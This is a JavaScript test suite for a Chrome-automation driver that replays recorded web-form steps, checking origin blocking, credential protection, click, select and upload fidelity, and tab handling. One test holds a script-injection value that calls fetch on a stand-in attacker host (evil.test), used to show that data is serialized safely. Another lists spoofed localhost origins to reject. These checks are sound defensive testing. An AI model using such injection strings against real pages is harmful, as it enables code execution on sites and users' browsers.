import test from 'node:test';
import assert from 'node:assert/strict';
import {BrowserDriver, isLocalServer, valueForStep} from '../src/browser.js';

// These are transport simulations, not a live Chrome/site acceptance test.
function fixture() {
  const commands = [],tabUpdates=[];
  const chrome = {
    debugger: {
      async sendCommand(source, method, params) { commands.push({source,method,params}); return {}; },
      async attach() {}, async detach() {}
    },
    tabs: {async get(id) {return {id,url:'https://example.test/form'};}, async create(){return{id:1,url:'about:blank'};},
      async update(id,patch){tabUpdates.push({id,...patch});return{id,url:'https://example.test/form'};}}
  };
  const driver = new BrowserDriver(chrome);
  driver.configure({origin:'https://example.test',steps:[]}, {tabId:1,tabIds:[1]});
  driver.ensureTab = async () => 1;
  driver.settle = async () => {};
  return {driver,commands,chrome,tabUpdates};
}
const match = {context:{tabId:1},result:{visible:true,type:'text',label:'Product name'}};

test('connection only accepts an uncredentialed loopback HTTP origin', () => {
  for(const url of ['http://127.0.0.1:3000','http://localhost:8080/']) assert.equal(isLocalServer(url),true);
  for(const url of ['https://localhost:3000','http://localhost.evil:3000','http://user:secret@localhost:3000','http://localhost:3000/api','http://192.168.1.4:3000','file:///tmp']) assert.equal(isLocalServer(url),false,url);
});

test('recorded repeated navigations are dispatched repeatedly, in order', async () => {
  const {driver,commands}=fixture();
  await driver.go('https://example.test/');
  await driver.go('https://example.test/');
  assert.deepEqual(commands.map(c=>[c.method,c.params.url]), [
    ['Page.navigate','https://example.test/'],['Page.navigate','https://example.test/']
  ]);
});

test('navigation outside the recording origin is rejected before dispatch', async () => {
  const {driver,commands}=fixture();
  await assert.rejects(driver.go('https://unrelated.test/'),{code:'ORIGIN_BLOCKED'});
  assert.equal(commands.length,0);
});

test('focused typing cannot enter product text into a Google authentication page', async () => {
  const {driver,commands,chrome}=fixture();
  chrome.tabs.get=async()=>({id:1,url:'https://accounts.google.com/signin'});
  await assert.rejects(driver.execute({op:'type'},'private product text',null),{code:'ORIGIN_BLOCKED'});
  assert.equal(commands.length,0);
});

test('focused typing uses trusted text input on its allowed origin', async () => {
  const {driver,commands}=fixture();
  await driver.execute({op:'type'},'Runtime data',null);
  assert.deepEqual(commands.map(c=>[c.method,c.params.text]),[['Input.insertText','Runtime data']]);
});

test('one literal click produces one trusted press and release', async () => {
  const {driver,commands}=fixture();
  driver.point=async()=>({x:12,y:34});
  await driver.execute({op:'click',target:'id=continue'},undefined,match);
  assert.deepEqual(commands.map(c=>c.params.type),['mouseMoved','mousePressed','mouseReleased']);
  assert.equal(commands[1].params.clickCount,1);
});

test('recorded double click preserves both clicks with CDP clickCount', async () => {
  const {driver,commands}=fixture();
  driver.point=async()=>({x:12,y:34});
  await driver.execute({op:'click',clickCount:2,target:'id=continue'},undefined,match);
  assert.deepEqual(commands.map(c=>[c.params.type,c.params.clickCount]),[
    ['mouseMoved',undefined],['mousePressed',1],['mouseReleased',1],['mousePressed',2],['mouseReleased',2]
  ]);
});

test('a navigation failure after a click does not automatically repeat the click', async () => {
  const {driver,commands}=fixture();
  driver.point=async()=>({x:12,y:34});
  driver.settle=async()=>{throw new Error('Navigation was interrupted');};
  await assert.rejects(driver.execute({op:'click',target:'id=publish'},undefined,match));
  assert.equal(commands.filter(c=>c.params.type==='mousePressed').length,1);
});

test('a hidden file chooser is activated without requesting an OS file path', async () => {
  const {driver}=fixture(); const payloads=[];
  driver.evaluate=async(_c,p)=>{payloads.push(p);return{ok:true};};
  await driver.execute({op:'click',target:'id=logo'},undefined,{context:{tabId:1},result:{type:'file',visible:false}});
  assert.deepEqual(payloads,[{mode:'clickHiddenFile',target:'id=logo'}]);
});

test('runtime form data replaces a recorded sample and must persist', async () => {
  const {driver}=fixture(); const payloads=[];
  driver.evaluate=async(_c,p)=>{payloads.push(p);return{ok:true};};
  const result=await driver.execute({op:'fill',target:'id=name',value:'Old sample'},'New customer',match);
  assert.deepEqual(payloads.map(p=>[p.mode,p.value]),[['fill','New customer'],['verifyValue','New customer']]);
  assert.equal(result.valueVerified,true);
});

test('a reset field fails instead of reporting completed data entry', async () => {
  const {driver}=fixture();
  driver.evaluate=async(_c,p)=>({ok:p.mode!=='verifyValue'});
  await assert.rejects(driver.execute({op:'fill',target:'id=name'},'New name',match),{code:'VALUE_REJECTED'});
});

test('native selection keeps the recorded values even when a stale client field supplies a different choice', async () => {
  const {driver,commands}=fixture(); const payloads=[];
  driver.evaluate=async(_c,p)=>{payloads.push(p);return{ok:true};};
  const step={op:'select',target:'id=category',fieldId:'legacy-choice',value:['Recorded A','Recorded B']};
  await driver.execute(step,['Wrong A','Wrong B'],match);
  assert.deepEqual(payloads[0],{mode:'select',target:'id=category',value:['Recorded A','Recorded B']});
  assert.deepEqual(valueForStep(step,{'legacy-choice':'Wrong'}),['Recorded A','Recorded B']);
  assert.equal(commands.some(c=>c.method==='Input.dispatchKeyEvent'),false,'standalone selectOption must not send Escape');
});

test('a recorded collapsed-select click followed by selectOption sends only one Escape pair',async()=>{
  const{driver,commands}=fixture();driver.point=async()=>({x:12,y:34});
  driver.evaluate=async()=>({ok:true});
  const found={context:{tabId:1},result:{visible:true,type:'select-one',nativeSelect:true,multiple:false,selectSize:0}};
  await driver.execute({op:'click',target:'id=licenseCost'},undefined,found);
  const selection=await driver.execute({op:'select',target:'id=licenseCost',value:'Freemium'},undefined,found);
  assert.deepEqual(commands.filter(c=>c.method==='Input.dispatchKeyEvent').map(c=>[c.params.type,c.params.key]),[['keyDown','Escape'],['keyUp','Escape']]);
  assert.equal(Object.hasOwn(selection,'nativePickerClosed'),false,'selectOption did not close a picker');
});

test('native listbox and multiple-select clicks send no Escape',async()=>{
  const{driver,commands}=fixture();driver.point=async()=>({x:12,y:34});
  for(const metadata of [{type:'select-multiple',multiple:true,selectSize:0},{type:'select-one',multiple:false,selectSize:4}]){
    const result=await driver.execute({op:'click',target:'id=listbox'},undefined,{context:{tabId:1},result:{visible:true,nativeSelect:true,...metadata}});
    assert.equal(result.nativePickerClosed,false);
  }
  assert.equal(commands.filter(c=>c.params.type==='mousePressed').length,2);
  assert.equal(commands.some(c=>c.method==='Input.dispatchKeyEvent'),false);
});

test('a native select click still runs once and closes its picker without changing value',async()=>{
  const{driver,commands}=fixture();driver.point=async()=>({x:12,y:34});
  const result=await driver.execute({op:'click',target:'id=licenseCost'},undefined,{context:{tabId:1},result:{visible:true,type:'select-one',nativeSelect:true}});
  assert.equal(commands.filter(c=>c.params.type==='mousePressed').length,1);
  assert.deepEqual(commands.filter(c=>c.method==='Input.dispatchKeyEvent').map(c=>[c.params.type,c.params.key]),[['keyDown','Escape'],['keyUp','Escape']]);
  assert.equal(result.nativePickerClosed,true);
});

test('native option click uses the exact recorded option and verifies its resulting selection',async()=>{
  const{driver,commands}=fixture();const calls=[];
  driver.evaluate=async(_c,p)=>{calls.push(p);return{ok:true,selected:['Freemium']};};
  const result=await driver.execute({op:'click',target:'id=recorded-option'},undefined,{context:{tabId:1},result:{visible:true,nativeOption:true}});
  assert.equal(calls[0].mode,'clickOption');assert.equal(calls[0].target,'id=recorded-option');
  assert.equal(calls.filter(c=>c.mode==='verifyOption').length,2);
  assert.equal(result.selectionVerified,true);assert.equal(result.recordedOption,'Freemium');
  assert.equal(commands.some(c=>c.method==='Input.dispatchMouseEvent'),false);
  assert.equal(commands.some(c=>c.method==='Input.dispatchKeyEvent'),false,'native option actions must not send Escape');
  assert.equal(Object.hasOwn(result,'nativePickerClosed'),false);
});

test('ARIA option clicks report selected only when the option itself confirms it',async()=>{
  const{driver,commands}=fixture();driver.point=async()=>({x:12,y:34});
  driver.evaluate=async()=>({found:false});
  const result=await driver.execute({op:'click',target:'id=react-select-3-option-2'},undefined,{context:{tabId:1},result:{visible:true,ariaOption:true,optionLabel:'Productivity'}});
  assert.equal(commands.filter(c=>c.params.type==='mousePressed').length,1);
  assert.equal(result.selectionObserved,false);assert.equal(result.optionMenuClosed,true);
});

test('a missing wrapper after selection fails at the exact target with selection diagnostics',async()=>{
  const{driver}=fixture();driver.lastSelection={target:'id=licenseCost',label:'Freemium'};
  driver.find=async()=>({context:null,result:null});driver.humanState=async()=>null;
  await assert.rejects(driver.waitTarget('xpath=//*[@id="mainContent"]/div[2]/form/div[8]',{timeout:1}),
    error=>error.code==='TARGET_NOT_FOUND'&&error.details.lastSelectionLabel==='Freemium'&&error.details.target.includes('div[8]'));
});

test('login credentials cannot be entered into a Google tab or another allowed origin',async()=>{
  const{driver,chrome,commands}=fixture();driver.origins.add('https://accounts.google.com');
  chrome.tabs.get=async()=>({id:1,url:'https://accounts.google.com/signin'});
  await assert.rejects(driver.signIn({unambiguous:true,context:{tabId:1,origin:'https://accounts.google.com'}},'client@example.test','secret'),{code:'ORIGIN_BLOCKED'});
  assert.equal(commands.length,0);
});

test('ambiguous login forms do not cause credentials or clicks to dispatch',async()=>{
  const{driver,commands}=fixture();
  await assert.rejects(driver.signIn({unambiguous:false},'client@example.test','secret'),{code:'SIGNIN_MANUAL'});
  assert.equal(commands.length,0);
});

test('email sign-in uses a visible same-origin form and only one login click',async()=>{
  const{driver,commands}=fixture();const payloads=[];
  driver.evaluate=async(_c,p)=>{payloads.push(p);return{ok:true};};driver.point=async(_c,_t,mode,extra)=>{assert.equal(mode,'loginButton');assert.equal(extra.expectedOrigin,'https://example.test');return{x:1,y:2};};
  await driver.signIn({unambiguous:true,context:{tabId:1,origin:'https://example.test'}},'client@example.test','ephemeral');
  assert.equal(payloads[0].expectedOrigin,'https://example.test');assert.equal(payloads[0].mode,'fillLogin');
  assert.equal(commands.filter(c=>c.params.type==='mousePressed').length,1);
});

test('upload obtains real server bytes, and a replacement is explicitly unverified', async () => {
  const {driver}=fixture(); const payloads=[];
  driver.evaluate=async(_c,p)=>{
    payloads.push(p);
    return p.mode==='upload'?{ok:true,files:[{name:'customer.png',size:4}]}:{found:false,ok:false};
  };
  const fetches=[];
  const result=await driver.execute({op:'upload',target:'id=logo',value:'C:\\fakepath\\old.png'},
    {assetId:'asset-1'},match,async asset=>{fetches.push(asset.assetId);return{name:'customer.png',data:'dGVzdA==',type:'image/png'};});
  assert.deepEqual(fetches,['asset-1']);
  assert.equal(payloads[0].files[0].data,'dGVzdA==');
  assert.equal(result.uploadAssigned,true);
  assert.equal(result.uploadPersistenceVerified,false);
  assert.equal(result.inputReplaced,true);
  assert.match(result.note,/unverified/);
});

test('an upload reset on the same input fails at that exact step', async () => {
  const {driver}=fixture();
  driver.evaluate=async(_c,p)=>p.mode==='upload'?{ok:true,files:[{name:'x.png',size:1}]}:{ok:false,files:[]};
  await assert.rejects(driver.execute({op:'upload',target:'id=logo'},{assetId:'a'},match,
    async()=>({name:'x.png',type:'image/png',data:'eA=='})),{code:'UPLOAD_REJECTED'});
});

test('optional empty upload clears FileList explicitly instead of skipping the step', async () => {
  const {driver}=fixture(); const payloads=[];
  driver.evaluate=async(_c,p)=>{payloads.push(p);return{ok:true,files:[]};};
  const result=await driver.execute({op:'upload',target:'id=logo'},[],match,async()=>{throw Error('No asset expected');});
  assert.deepEqual(payloads[0].files,[]);
  assert.equal(result.uploadPersistenceVerified,true);
});

test('unsupported compiled operations fail rather than appearing to succeed', async () => {
  const {driver}=fixture();
  await assert.rejects(driver.execute({op:'invented',target:'id=x'},null,match),{code:'UNSUPPORTED_OPERATION'});
});

test('packaged DOM function is the only evaluated source; data is JSON serialized', async () => {
  const {driver,commands}=fixture();
  const attack='\"); fetch("https://evil.test"); //';
  await driver.evaluate({tabId:1,id:42},{mode:'fill',target:'id=name',value:attack});
  assert.equal(commands[0].method,'Runtime.evaluate');
  const expression=commands[0].params.expression;
  assert.ok(expression.endsWith(`)(${JSON.stringify({mode:'fill',target:'id=name',value:attack})})`));
  assert.equal(commands[0].params.contextId,42);
});

test('selectWindow tab=1 and tab=0 activate the corresponding recording-owned tabs',async()=>{
  const{driver,tabUpdates}=fixture();
  driver.onCreated({id:2,openerTabId:1,url:'https://example.test/second'});
  assert.deepEqual(driver.tabOrder,[1,2]);
  const second=await driver.execute({op:'switchTab',tabIndex:1},undefined,null);
  assert.equal(second.tabIndex,1);assert.equal(driver.currentTabId,2);
  const first=await driver.execute({op:'switchTab',tabIndex:0},undefined,null);
  assert.equal(first.selectedRecordedTab,true);assert.equal(driver.currentTabId,1);
  assert.deepEqual(tabUpdates,[{id:2,active:true},{id:1,active:true}]);
});

test('selectWindow tab=-1 selects the final recording-owned tab only',async()=>{
  const {driver,tabUpdates}=fixture();
  driver.onCreated({id:2,openerTabId:1});driver.onCreated({id:3,url:'https://example.test/unrelated'});
  const selected=await driver.switchTab(-1);
  assert.equal(selected.tabId,2);assert.equal(driver.currentTabId,2);
  assert.deepEqual(tabUpdates,[{id:2,active:true}]);
});

test('recorded React Select missing option opens exact group once with ArrowDown',async()=>{
  const {driver,commands}=fixture();
  let found=false;let opens=0;
  driver.contexts=async()=>[{tabId:1}];
  driver.find=async()=>found?{context:{tabId:1},result:{visible:true,ariaOption:true,optionLabel:'Category'}}:{context:null,result:null};
  driver.evaluate=async(_context,p)=>p.mode==='reactMenuState'?{hasInput:true,open:false}:p.mode==='reactFocus'?{focused:true}:null;
  driver.send=async(_source,method,params)=>{commands.push({method,params});if(method==='Input.dispatchKeyEvent'&&params.type==='keyUp'){opens++;found=true;}return{}};
  const result=await driver.waitTarget('xpath=//*[@id="react-select-tags-option-0"]/div/span',{timeout:2500});
  assert.equal(opens,1);assert.equal(result.result.optionLabel,'Category');
  assert.deepEqual(commands.filter(c=>c.method==='Input.dispatchKeyEvent').map(c=>c.params.key),['ArrowDown','ArrowDown']);
});

test('selectWindow never substitutes an unrelated Chrome tab',async()=>{
  const{driver,tabUpdates}=fixture();
  driver.onCreated({id:99,url:'https://example.test/unrelated'});
  assert.deepEqual(driver.tabOrder,[1]);
  await assert.rejects(driver.execute({op:'switchTab',tabIndex:1,line:12},undefined,null),
    error=>error.code==='TAB_UNAVAILABLE'&&/preceding recorded popup/.test(error.message));
  assert.equal(tabUpdates.length,0);
});

test('closed tab slots stay closed instead of reindexing later popups',async()=>{
  const{driver,tabUpdates}=fixture();
  driver.onCreated({id:2,openerTabId:1});driver.onRemoved(2);driver.onCreated({id:3,openerTabId:1});
  assert.deepEqual(driver.tabOrder,[1,2,3]);
  await assert.rejects(driver.switchTab(1),{code:'TAB_UNAVAILABLE'});
  assert.equal(tabUpdates.length,0);
  await driver.switchTab(2);assert.deepEqual(tabUpdates,[{id:3,active:true}]);
});

test('an explicit tab selection pins subsequent target lookup to that tab',async()=>{
  const{driver}=fixture();driver.onCreated({id:2,openerTabId:1});
  await driver.switchTab(1);
  const contexts=await driver.contexts();
  assert.ok(contexts.length>0);assert.ok(contexts.every(c=>c.tabId===2));
  driver.onUpdated(1,{url:'https://example.test/background'},{id:1,url:'https://example.test/background'});
  assert.equal(driver.currentTabId,2);
});

test('resume restores original tab slots and explicit selection from the checkpoint',async()=>{
  const{driver}=fixture();
  driver.configure({origin:'https://example.test',steps:[]},{tabId:3,tabIds:[1,3],tabOrder:[1,2,3],selectedTabId:3});
  assert.deepEqual(driver.tabOrder,[1,2,3]);assert.equal(driver.selectedTabId,3);
  await assert.rejects(driver.switchTab(1),{code:'TAB_UNAVAILABLE'});
  await driver.switchTab(0);assert.equal(driver.currentTabId,1);
});

test('AI Pulse feature runner adds ten separate values, each confirmed before the next',async()=>{
  const {driver,commands}=fixture();const values=Array.from({length:10},(_,i)=>`Feature ${i+1}`),added=new Set();let pending='';
  driver.point=async()=>({x:12,y:34});driver.waitTarget=async()=>match;
  driver.evaluate=async(_c,p)=>{
    if(p.mode==='featureState')return {ok:true,added:added.has(p.value),empty:pending==='',focused:true};
    if(p.mode==='fill'){pending=p.value;return {ok:true};}
    throw Error('Unexpected mode '+p.mode);
  };
  const send=driver.send.bind(driver);driver.send=async(source,method,params)=>{const result=await send(source,method,params);if(params.key==='Enter'&&params.type==='keyDown'){added.add(pending);pending='';}return result;};
  const result=await driver.execute({op:'featureList',target:'id=features',expectedType:'text'},values,match);
  assert.equal(result.featureCount,10);assert.deepEqual([...added],values);
  assert.equal(commands.filter(c=>c.params.key==='Enter'&&c.params.type==='keyDown').length,10);
  await driver.execute({op:'featureList',target:'id=features',expectedType:'text'},values,match);
  assert.equal(commands.filter(c=>c.params.key==='Enter'&&c.params.type==='keyDown').length,10,'retry does not duplicate confirmed chips');
});
test('pricing checkbox uses requested state and does not toggle it on retry',async()=>{
  const {driver,commands}=fixture();let checked=false;driver.point=async()=>({x:12,y:34});driver.evaluate=async()=>({ok:true,checked});
  const send=driver.send.bind(driver);driver.send=async(source,method,params)=>{const result=await send(source,method,params);if(params.type==='mouseReleased')checked=!checked;return result;};
  const found={context:{tabId:1},result:{visible:true,type:'checkbox'}};
  assert.equal((await driver.execute({op:'setBoolean',target:'id=trial'},true,found)).valueVerified,true);
  assert.equal((await driver.execute({op:'setBoolean',target:'id=trial'},true,found)).alreadySet,true);
  assert.equal(commands.filter(c=>c.params.type==='mousePressed').length,1);
});

test('FindASaaS verifies the exact category chip and does not toggle an already selected category',async()=>{
  const {driver,commands}=fixture();
  const step={op:'click',target:'findasaas=category-option-1',siteAction:'category-option'};
  const found={context:{tabId:1},result:{...match.result,ariaOption:true,optionLabel:'Video & Screen Capture',matches:1}};
  let selected=false;driver.evaluate=async(_ctx,p)=>p.mode==='findasaasGroupState'?{ok:true,added:selected}:{};
  driver.click=async()=>{commands.push('category-click');selected=true;};
  assert.equal((await driver.execute(step,undefined,found)).selectionVerified,true);
  assert.equal((await driver.execute(step,undefined,found)).alreadySet,true);assert.deepEqual(commands,['category-click']);
});
test('FindASaaS uses each exact client tag and avoids adding an existing chip twice',async()=>{
  const {driver,commands}=fixture();const step={op:'click',target:'findasaas=tag-add',siteAction:'tag-add'};
  let added=false;driver.evaluate=async()=>({ok:true,added,empty:added,value:added?'':'Customer support'});
  driver.click=async()=>{commands.push('add');added=true;};
  assert.equal((await driver.execute(step,'Customer support',match)).valueVerified,true);
  assert.equal((await driver.execute(step,'Customer support',match)).alreadySet,true);
  assert.deepEqual(commands,['add']);
  added=false;await assert.rejects(driver.execute(step,'Different value',match),{code:'VALUE_REJECTED'});
  assert.deepEqual(commands,['add']);
});
test('FindASaaS does not allow a second save without first-save rejection evidence or with a lost category',async()=>{
  const {driver}=fixture();
  const steps=[{siteAction:'category-option'},{siteAction:'category-option'},{siteAction:'first-save'},{siteAction:'seo-open'},{siteAction:'final-save'}];
  const run={steps,values:{findasaas_tag_1:'A',findasaas_tag_2:'B',findasaas_tag_3:'C'},events:[{kind:'step_completed',index:0,details:{selectionVerified:true,recordedOption:'Category A'}},{kind:'step_completed',index:1,details:{selectionVerified:true,recordedOption:'Category B'}},{kind:'step_completed',index:2,details:{}}]};
  driver.findasaasState=async()=>({context:null,result:null});
  await assert.rejects(driver.guardFindasaas(run,steps[3]),{code:'SUBMISSION_UNCERTAIN'});
  driver.findasaasState=async p=>({context:{tabId:1},result:p.mode==='findasaasSaveState'?{ok:true,rejected:true}:{ok:true,added:true}});
  await driver.guardFindasaas(run,steps[3]);await assert.rejects(driver.guardFindasaas(run,steps[4]),{code:'SUBMISSION_UNCERTAIN'});
  run.events.push({kind:'step_completed',index:3,details:{firstSaveRejected:true}});await driver.guardFindasaas(run,steps[4]);
  driver.findasaasState=async p=>({context:{tabId:1},result:p.mode==='findasaasSaveState'?{ok:true,rejected:true}:{ok:true,added:p.value!=='Category B'}});
  await assert.rejects(driver.guardFindasaas(run,steps[4]),{code:'VALUE_REJECTED'});
});
